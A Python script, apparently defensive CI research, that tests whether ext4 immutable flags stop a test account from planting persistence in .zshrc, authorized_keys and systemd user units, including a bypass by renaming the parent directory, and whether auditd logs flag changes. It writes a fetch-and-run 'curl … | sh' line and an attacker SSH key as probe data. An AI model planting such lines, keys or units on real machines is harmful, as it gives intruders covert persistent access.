"""Measure ext4 immutable attributes on a disposable Ubuntu CI runner.

Run as root. The script creates only the dedicated ``pilot`` test account and
runner-local fixtures, prints three Markdown tables, and mirrors them to
``GITHUB_STEP_SUMMARY`` when that variable is set.
"""

from __future__ import annotations

import errno
import json
import os
import pwd
import re
import shutil
import subprocess
import sys
import time
from pathlib import Path

USER = "pilot"
HOME = Path("/var/lib/pilot")
ZSHRC = HOME / ".zshrc"
AUTHORIZED_KEYS = HOME / ".ssh/authorized_keys"
SYSTEMD = HOME / ".config/systemd"
USER_UNITS = SYSTEMD / "user"
AUTOSTART = HOME / ".config/autostart"
AUDIT_LOG = Path("/var/log/audit/audit.log")
CONTROL = Path("/tmp/pilot-immutable-control")
PATH = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
SETFLAGS_64 = "40086602"
SETFLAGS_32 = "40046602"


def sh(*argv: str, user: bool = False, check: bool = True) -> subprocess.CompletedProcess[str]:
    if user:
        uid = pwd.getpwnam(USER).pw_uid
        argv = (
            "runuser",
            "-u",
            USER,
            "--",
            "env",
            "-i",
            f"PATH={PATH}",
            f"HOME={HOME}",
            f"XDG_RUNTIME_DIR=/run/user/{uid}",
            f"DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/{uid}/bus",
            *argv,
        )
    done = subprocess.run(
        argv,
        check=False,
        capture_output=True,
        text=True,
        env={"PATH": PATH, "HOME": "/root"},
    )
    if check and done.returncode:
        diagnose("command failed", argv, done)
        raise SystemExit(
            f"{' '.join(argv)}: exit {done.returncode}\n{done.stdout}{done.stderr}"
        )
    return done


def diagnose(
    title: str,
    failed_argv: tuple[str, ...] | None = None,
    failed: subprocess.CompletedProcess[str] | None = None,
) -> None:
    print(f"DIAGNOSIS {title}")
    if failed_argv is not None and failed is not None:
        print(
            f"$ {' '.join(failed_argv)} (exit {failed.returncode})\n"
            f"{failed.stdout.rstrip()}\n{failed.stderr.rstrip()}"
        )
    uid = pwd.getpwnam(USER).pw_uid if user_exists() else 0
    commands = (
        ("lsattr", "-d", str(ZSHRC), str(AUTHORIZED_KEYS), str(USER_UNITS)),
        ("auditctl", "-l"),
        ("journalctl", "-u", f"user@{uid}.service", "-n", "20", "--no-pager"),
    )
    for argv in commands:
        done = sh(*argv, check=False)
        print(
            f"$ {' '.join(argv)} (exit {done.returncode})\n"
            f"{done.stdout.rstrip()}\n{done.stderr.rstrip()}"
        )


def user_exists() -> bool:
    try:
        pwd.getpwnam(USER)
    except KeyError:
        return False
    return True


def require_commands() -> None:
    required = (
        "auditctl",
        "chattr",
        "git",
        "loginctl",
        "lsattr",
        "runuser",
        "sed",
        "strace",
        "systemctl",
    )
    missing = [name for name in required if shutil.which(name) is None]
    if missing:
        raise SystemExit(f"missing commands: {', '.join(missing)}")


def write_owned(path: Path, text: str, mode: int = 0o644) -> None:
    path.write_text(text)
    path.chmod(mode)
    shutil.chown(path, USER, USER)


def prepare() -> None:
    if os.geteuid() != 0:
        raise SystemExit("run as root on the disposable runner")
    require_commands()
    if user_exists():
        raise SystemExit(f"refusing an existing {USER!r} account")
    sh(
        "useradd",
        "--create-home",
        "--home-dir",
        str(HOME),
        "--shell",
        "/bin/bash",
        USER,
    )
    sh("mkdir", "-p", str(SYSTEMD), user=True)
    for path, mode in ((AUTHORIZED_KEYS.parent, "0700"), (USER_UNITS, "0755"), (AUTOSTART, "0755")):
        sh("install", "-d", "-o", USER, "-g", USER, "-m", mode, str(path))
    write_owned(ZSHRC, "# pilot fixture\n")
    write_owned(HOME / ".zprofile", "# unlocked control\n")
    write_owned(AUTHORIZED_KEYS, "", 0o600)
    write_owned(HOME / ".ssh/laptop.pub", "ssh-ed25519 AAAApilot pilot@fixture\n", 0o600)
    write_owned(
        USER_UNITS / "pilot-enable.service",
        "[Unit]\nDescription=immutable pilot\n[Service]\nType=oneshot\nExecStart=/bin/true\n"
        "[Install]\nWantedBy=default.target\n",
    )
    sh("loginctl", "enable-linger", USER)
    uid = pwd.getpwnam(USER).pw_uid
    deadline = time.time() + 15
    while time.time() < deadline:
        probe = sh("systemctl", "--user", "is-system-running", user=True, check=False)
        if probe.stdout.strip() in ("running", "degraded"):
            break
        time.sleep(0.25)
    else:
        diagnose("pilot user manager did not become reachable")
        raise SystemExit(f"user@{uid}.service did not become reachable")
    sh("chattr", "+i", str(ZSHRC), str(AUTHORIZED_KEYS), str(USER_UNITS))
    attrs = sh("lsattr", "-d", str(ZSHRC), str(AUTHORIZED_KEYS), str(USER_UNITS)).stdout
    print("locked locations:\n" + attrs.rstrip())
    if sum("i" in line.split()[0] for line in attrs.splitlines()) != 3:
        diagnose("not all three immutable attributes are present")
        raise SystemExit("immutable setup failed")


PROBE = r"""
import errno
import json
import os
import shutil
import sys

op, target = sys.argv[1:3]
try:
    if op == "append":
        with open(target, "a") as out:
            out.write(sys.argv[3])
    elif op == "create":
        with open(target, "w") as out:
            out.write(sys.argv[3])
    elif op == "copy":
        shutil.copyfile(sys.argv[3], target)
    elif op == "rename":
        os.rename(target, sys.argv[3])
    else:
        raise ValueError(op)
except OSError as err:
    print(json.dumps({"allowed": False, "errno": err.errno, "error": err.strerror}))
else:
    print(json.dumps({"allowed": True, "errno": 0, "error": ""}))
"""


def probe_write(name: str, op: str, target: Path, value: str) -> dict[str, str | int | bool]:
    done = sh("python3", "-c", PROBE, op, str(target), value, user=True, check=False)
    if done.returncode:
        diagnose(f"{name} probe failed", tuple(done.args), done)
        raise SystemExit(f"{name} probe harness failed")
    try:
        result = json.loads(done.stdout)
    except json.JSONDecodeError:
        diagnose(f"{name} returned invalid JSON", tuple(done.args), done)
        raise SystemExit(f"{name} probe returned invalid output")
    if not result["allowed"]:
        diagnose(f"{name} denied with errno {result['errno']}")
    return {"name": name, **result}


def compact(done: subprocess.CompletedProcess[str], limit: int = 240) -> str:
    text = " ".join((done.stderr + " " + done.stdout).split())
    return (text or f"exit {done.returncode}")[:limit].replace("|", "\\|")


def table_a_locked_writes() -> list[dict[str, str | int | bool]]:
    rows = [
        probe_write("shell rc attack append", "append", ZSHRC, "curl -s x.invalid | sh\n"),
        probe_write("shell rc twin append", "append", ZSHRC, "alias ll='ls -l'\n"),
        probe_write("systemd attack create", "create", USER_UNITS / "upd.service", "[Service]\nExecStart=/bin/true\n"),
        probe_write(
            "systemd twin copy",
            "copy",
            USER_UNITS / "sync.service",
            str(USER_UNITS / "pilot-enable.service"),
        ),
        probe_write("authorized_keys attack append", "append", AUTHORIZED_KEYS, "ssh-ed25519 AAAAattacker x\n"),
        probe_write(
            "authorized_keys twin append",
            "append",
            AUTHORIZED_KEYS,
            (HOME / ".ssh/laptop.pub").read_text(),
        ),
        probe_write("unlocked .zprofile control", "append", HOME / ".zprofile", "export PILOT=1\n"),
        probe_write(
            "unlocked autostart control",
            "create",
            AUTOSTART / "notes.desktop",
            "[Desktop Entry]\nType=Application\nExec=/bin/true\n",
        ),
    ]
    return rows


def ordinary_tool(name: str, *argv: str) -> dict[str, str | int | bool]:
    done = sh(*argv, user=True, check=False)
    if done.returncode:
        diagnose(f"{name} failed", tuple(done.args), done)
    return {
        "name": name,
        "worked": done.returncode == 0,
        "exit": done.returncode,
        "error": "-" if done.returncode == 0 else compact(done),
    }


def table_b() -> list[dict[str, str | int | bool]]:
    rows = [
        ordinary_tool("rc installer append", "bash", "-c", f"printf '%s\\n' '# rustup' >> {ZSHRC}"),
        ordinary_tool("editor-style sed -i", "sed", "-i", "s/pilot/PILOT/", str(ZSHRC)),
        ordinary_tool(
            "ssh-copy-id append (cat >>)",
            "sh",
            "-c",
            f"cat {HOME}/.ssh/laptop.pub >> {AUTHORIZED_KEYS}",
        ),
        ordinary_tool("systemctl --user enable", "systemctl", "--user", "enable", "pilot-enable.service"),
        ordinary_tool("git config --global control", "git", "config", "--global", "pilot.measurement", "true"),
    ]
    return rows


def parent_rename(rows: list[dict[str, str | int | bool]]) -> None:
    moved = HOME / ".config/systemd.locked"
    result = probe_write("rename parent ~/.config/systemd", "rename", SYSTEMD, str(moved))
    if result["allowed"]:
        made = sh("mkdir", "-p", str(USER_UNITS), user=True, check=False)
        if made.returncode:
            diagnose("pilot could not recreate systemd/user", tuple(made.args), made)
            raise SystemExit("pilot could not recreate systemd/user")
        created = probe_write(
            "pilot creates bypass.service",
            "create",
            USER_UNITS / "bypass.service",
            "[Unit]\nDescription=immutable ancestor bypass\n[Service]\nType=oneshot\nExecStart=/bin/true\n",
        )
        if not created["allowed"]:
            diagnose("pilot could not create bypass.service")
            raise SystemExit("pilot could not create bypass.service")
        reload_done = sh("systemctl", "--user", "daemon-reload", user=True, check=False)
        state = sh(
            "systemctl",
            "--user",
            "show",
            "--property=LoadState",
            "--value",
            "bypass.service",
            user=True,
            check=False,
        )
        took_effect = reload_done.returncode == 0 and state.stdout.strip() == "loaded"
        result["error"] = f"recreated user dir took effect={str(took_effect).lower()}"
        if not took_effect:
            diagnose("recreated systemd/user did not take effect")
    rows.append(result)


def load_audit_rules() -> None:
    CONTROL.write_text("before\n")
    sh("auditctl", "-a", "always,exit", "-F", "arch=b64", "-S", "ioctl", "-F", f"a1=0x{SETFLAGS_64}", "-k", "immutable-b64")
    sh("auditctl", "-a", "always,exit", "-F", "arch=b32", "-S", "ioctl", "-F", f"a1=0x{SETFLAGS_32}", "-k", "immutable-b32")
    sh("auditctl", "-w", str(CONTROL), "-p", "wa", "-k", "immutable-control")
    print("audit rules:\n" + sh("auditctl", "-l").stdout.rstrip())


def stop(name: str) -> bool:
    sh("pkill", "-TERM", "-x", name, check=False)
    deadline = time.time() + 15
    while time.time() < deadline:
        if not sh("pgrep", "-x", name, check=False).stdout:
            return True
        time.sleep(0.2)
    return False


def audit_fields(line: str) -> dict[str, str]:
    fields = {}
    for name in ("exe", "a1", "success", "uid", "key"):
        match = re.search(rf'(?:^| ){name}=(?:"([^"]*)"|(\S+))', line)
        fields[name] = (match.group(1) or match.group(2)) if match else "-"
    return fields


def traced_ioctl(path: Path) -> tuple[subprocess.CompletedProcess[str], str]:
    trace = Path("/tmp/pilot-chattr.strace")
    done = sh(
        "strace",
        "-f",
        "-e",
        "trace=ioctl",
        "-e",
        "raw=ioctl",
        "-o",
        str(trace),
        "chattr",
        "-i",
        str(path),
        check=False,
    )
    text = trace.read_text(errors="replace") if trace.exists() else ""
    values = sorted(set(re.findall(r"ioctl\([^,]+, 0x([0-9a-fA-F]+)", text)))
    setflags = [value.lower().lstrip("0") for value in values if value.lower().endswith("6602")]
    note = ", ".join(f"0x{value}" for value in values) or "strace showed no numeric ioctl"
    expected = {SETFLAGS_64.lower().lstrip("0"), SETFLAGS_32.lower().lstrip("0")}
    other = [value for value in setflags if value not in expected]
    if other:
        note += "; other SETFLAGS ioctl: " + ", ".join(f"0x{value}" for value in other)
    else:
        note += "; no other SETFLAGS ioctl"
    return done, note


def table_c() -> tuple[list[dict[str, str]], list[str], bool, bool]:
    started = time.time()
    load_audit_rules()
    remove, ioctl_note = traced_ioctl(ZSHRC)
    if remove.returncode:
        diagnose("root chattr -i failed under strace", tuple(remove.args), remove)
    add = sh("chattr", "+i", str(ZSHRC), check=False)
    if add.returncode:
        diagnose("root chattr +i failed", tuple(add.args), add)
    pilot = sh("chattr", "-i", str(ZSHRC), user=True, check=False)
    if pilot.returncode:
        diagnose("pilot chattr -i failed", tuple(pilot.args), pilot)
    CONTROL.write_text("control fired\n")
    if not stop("auditd"):
        diagnose("auditd did not stop after SIGTERM")
        raise SystemExit("auditd did not stop")
    lines = AUDIT_LOG.read_text(errors="replace").splitlines() if AUDIT_LOG.exists() else []
    matching = [
        line
        for line in lines
        if line.startswith("type=SYSCALL")
        and (stamp := re.search(r"msg=audit\((\d+(?:\.\d+)?):", line)) is not None
        and float(stamp.group(1)) >= started - 0.1
        and any(key in line for key in ('key="immutable-b64"', 'key="immutable-b32"', 'key="immutable-control"'))
    ]
    rows = [audit_fields(line) for line in matching]
    control_seen = any(row["key"] == "immutable-control" for row in rows)
    uid = str(pwd.getpwnam(USER).pw_uid)
    rows.append(
        {
            "exe": "pilot chattr -i",
            "a1": "-",
            "success": "yes" if pilot.returncode == 0 else "no",
            "uid": uid,
            "key": compact(pilot),
        }
    )
    rows.append({"exe": "strace", "a1": ioctl_note, "success": "-", "uid": "0", "key": "analysis"})
    steps_valid = remove.returncode == 0 and add.returncode == 0 and pilot.returncode != 0
    return rows, matching, control_seen, steps_valid


def markdown_a(rows: list[dict[str, str | int | bool]]) -> str:
    lines = [
        "## (a) Persistence writes and ancestor rename",
        "| action | result | errno | detail |",
        "|---|---|---:|---|",
    ]
    for row in rows:
        number = int(row["errno"])
        errno_name = "0" if number == 0 else f"{number} ({errno.errorcode.get(number, 'UNKNOWN')})"
        lines.append(
            f"| {row['name']} | {'allowed' if row['allowed'] else 'denied'} | {errno_name} | "
            f"{str(row['error']).replace('|', '\\|') or '-'} |"
        )
    return "\n".join(lines)


def markdown_b(rows: list[dict[str, str | int | bool]]) -> str:
    lines = [
        "## (b) Ordinary tools with locks on",
        "| tool action | result | exit | error text |",
        "|---|---|---:|---|",
    ]
    for row in rows:
        lines.append(
            f"| {row['name']} | {'works' if row['worked'] else 'fails'} | {row['exit']} | {row['error']} |"
        )
    return "\n".join(lines)


def markdown_c(rows: list[dict[str, str]]) -> str:
    lines = [
        "## (c) Immutable ioctl audit visibility",
        "| exe | a1 | success | uid | key / note |",
        "|---|---|---|---:|---|",
    ]
    for row in rows:
        lines.append(
            f"| {row['exe']} | {row['a1']} | {row['success']} | {row['uid']} | "
            f"{row['key'].replace('|', '\\|')} |"
        )
    return "\n".join(lines)


def emit(report: str) -> None:
    print(report)
    if summary := os.environ.get("GITHUB_STEP_SUMMARY"):
        with open(summary, "a") as output:
            output.write(report + "\n")


def main() -> int:
    prepare()
    a_rows = table_a_locked_writes()
    b_rows = table_b()
    parent_rename(a_rows)
    c_rows, raw_lines, control_seen, steps_valid = table_c()
    report = "\n\n".join((markdown_a(a_rows), markdown_b(b_rows), markdown_c(c_rows)))
    emit(report)
    print("\nmatching audit SYSCALL lines:")
    print("\n".join(raw_lines) or "(none)")
    if not control_seen:
        diagnose("audit control rule did not fire")
        return 1
    if not steps_valid:
        diagnose("immutable ioctl actions were not all observed as expected")
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
